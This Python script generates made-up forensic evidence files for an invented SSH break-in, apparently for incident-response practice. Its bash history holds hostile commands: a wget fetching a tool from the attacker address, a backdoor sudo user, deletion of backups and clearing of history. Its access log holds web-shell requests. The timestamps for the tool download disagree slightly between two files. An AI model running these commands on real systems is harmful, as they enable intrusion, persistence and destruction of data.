"""Writes the sample evidence files for one invented break-in. No real system.

It creates four kinds of evidence, the way a real server would leave them:
  evidence/auth.log       - who logged in (SSH)
  evidence/access.log     - web requests to the server
  evidence/bash_history   - commands typed on the server
  evidence/file_events.csv- files created, changed or deleted

The story (all on 3 November 2026, times in +04:00):
  A normal admin works in the morning. In the afternoon an outside address
  guesses the SSH password, logs in, drops a web shell, makes a new user,
  downloads a tool, and deletes the backups.
Run: python make_evidence.py
"""
from pathlib import Path

EV = Path(__file__).parent / "evidence"
EV.mkdir(exist_ok=True)

ATTACKER = "203.0.113.66"   # an outside address (TEST-NET range, not a real host)
ADMIN_IP = "10.0.0.5"       # the real admin, inside the company

auth = """\
Nov  3 08:02:11 web01 sshd[901]: Accepted password for admin from 10.0.0.5 port 51002 ssh2
Nov  3 09:15:44 web01 sshd[944]: Accepted password for admin from 10.0.0.5 port 51110 ssh2
Nov  3 14:03:01 web01 sshd[1501]: Failed password for root from 203.0.113.66 port 44101 ssh2
Nov  3 14:03:04 web01 sshd[1502]: Failed password for root from 203.0.113.66 port 44102 ssh2
Nov  3 14:03:08 web01 sshd[1503]: Failed password for root from 203.0.113.66 port 44103 ssh2
Nov  3 14:03:12 web01 sshd[1504]: Failed password for admin from 203.0.113.66 port 44110 ssh2
Nov  3 14:03:20 web01 sshd[1510]: Accepted password for admin from 203.0.113.66 port 44120 ssh2
Nov  3 16:40:02 web01 sshd[1777]: Accepted password for admin from 10.0.0.5 port 51330 ssh2
"""
(EV / "auth.log").write_text(auth, encoding="utf-8")

access = """\
10.0.0.5 - - [03/Nov/2026:08:05:12 +0400] "GET /admin/dashboard HTTP/1.1" 200 5312
10.0.0.5 - - [03/Nov/2026:09:20:01 +0400] "GET /reports/q3.pdf HTTP/1.1" 200 88211
203.0.113.66 - - [03/Nov/2026:13:58:40 +0400] "GET /admin/ HTTP/1.1" 401 180
203.0.113.66 - - [03/Nov/2026:13:59:05 +0400] "GET /.env HTTP/1.1" 404 152
203.0.113.66 - - [03/Nov/2026:13:59:31 +0400] "GET /wp-login.php HTTP/1.1" 404 152
203.0.113.66 - - [03/Nov/2026:14:10:22 +0400] "POST /upload.php HTTP/1.1" 200 45
203.0.113.66 - - [03/Nov/2026:14:12:50 +0400] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 64
203.0.113.66 - - [03/Nov/2026:14:21:33 +0400] "GET /uploads/shell.php?cmd=whoami HTTP/1.1" 200 20
10.0.0.5 - - [03/Nov/2026:16:42:10 +0400] "GET /admin/dashboard HTTP/1.1" 200 5312
"""
(EV / "access.log").write_text(access, encoding="utf-8")

# bash history with epoch timestamps, like Linux writes with HISTTIMEFORMAT.
# 03 Nov 2026 in +04:00: 14:15:00 = epoch 1793700900
bash = """\
#1793700900
id
#1793700930
whoami
#1793701050
wget http://203.0.113.66/tool.sh -O /tmp/tool.sh
#1793701110
useradd -m -s /bin/bash support2
#1793701140
usermod -aG sudo support2
#1793701260
rm -rf /var/backups/
#1793701320
history -c
"""
(EV / "bash_history").write_text(bash, encoding="utf-8")

files = """\
timestamp,path,action
2026-11-03T08:06:00+04:00,/var/www/admin/notes.txt,modified
2026-11-03T14:10:23+04:00,/var/www/uploads/shell.php,created
2026-11-03T14:15:51+04:00,/tmp/tool.sh,created
2026-11-03T14:21:00+04:00,/var/backups/,deleted
2026-11-03T16:45:00+04:00,/var/www/admin/notes.txt,modified
"""
(EV / "file_events.csv").write_text(files, encoding="utf-8")

print("Wrote 4 evidence files to evidence/")
